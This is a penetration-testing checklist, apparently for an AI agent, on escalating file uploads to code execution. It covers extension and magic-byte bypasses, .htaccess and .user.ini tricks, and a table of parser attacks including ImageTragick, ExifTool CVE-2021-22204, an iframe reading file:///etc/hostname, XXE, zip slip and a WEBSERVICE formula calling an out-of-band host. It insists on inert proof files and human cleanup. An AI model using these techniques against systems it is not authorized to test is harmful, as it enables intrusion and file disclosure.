# 05 — File upload & processing → RCE

## Direct code upload (the web server executes your file)
- Find where uploads are STORED and SERVED (same origin? path predictable? response gives URL?).
- Extensions: `.php .phtml .php5 .phar .pht` · `.jsp .jspx` · `.aspx .ashx .asmx .cer` · `.cgi .pl`; case `.pHp`;
  double `.php.jpg` (Apache AddHandler), `.php%00.jpg` (old), trailing dot/space (Windows), `::$DATA` (IIS).
- Content-Type / magic-byte checks: `GIF89a;` prefix, polyglot JPEG with comment.
- Config uploads: `.htaccess` (`AddType application/x-httpd-php .jpg`), `web.config`, `.user.ini` (auto_prepend_file).
- **Proof file** = inert marker that proves execution WITHOUT taking commands:
  PHP `<?php echo 1847*593; ?>` → page shows `1095271`. JSP `<%= 1847*593 %>`. ASPX `<%= 1847*593 %>`.
  NEVER a file with `system($_GET[...])`. Note the uploaded path and ask the human to delete it (or delete via the app).

## Processing pipelines (the server PARSES your file)
| processor | technique | safe proof |
|---|---|---|
| ImageMagick | MVG/SVG `url(https://oob/)`, `msl:`, old ImageTragick `|` coders, Ghostscript in PS/EPS/PDF | OOB fetch |
| Ghostscript (EPS/PS/PDF → image) | `-dSAFER` bypass CVEs (check version) | OOB / arithmetic in output image |
| ExifTool < 12.24 | DjVu metadata eval (CVE-2021-22204) | OOB DNS |
| ffmpeg | HLS playlist `#EXT-X` with `http://oob/` → SSRF; `file://` → LFI (report as SSRF/LFI) | OOB |
| LibreOffice/soffice | macros (usually disabled), `=WEBSERVICE("http://oob")` in CSV/XLSX, external links | OOB |
| wkhtmltopdf / headless Chrome PDF | HTML injection → `<iframe src=file:///etc/hostname>` (LFI) / SSRF / JS exec in renderer | OOB, rendered text |
| XML-based (docx/xlsx/svg/odt) | XXE → file read / SSRF (it's XXE, report as such) | OOB |
| archive extraction | zip slip `../../` names → write outside dir (potential RCE via overwrite) | write a harmless NEW file name only if checkpoint OK; usually stop at "path traversal in extraction confirmed" by listing |
| pickle/joblib/ML model upload | `__reduce__` | OOB DNS |
| YAML/config import | unsafe load | OOB DNS |

## Steps
1. Upload a normal file, map: where stored, served from where, what transformations (resized? converted? EXIF stripped?).
2. Fingerprint the processor (EXIF in output, error messages, conversion artefacts, `Producer` in generated PDFs).
3. Pick the technique for THAT processor/version → OOB proof → record.
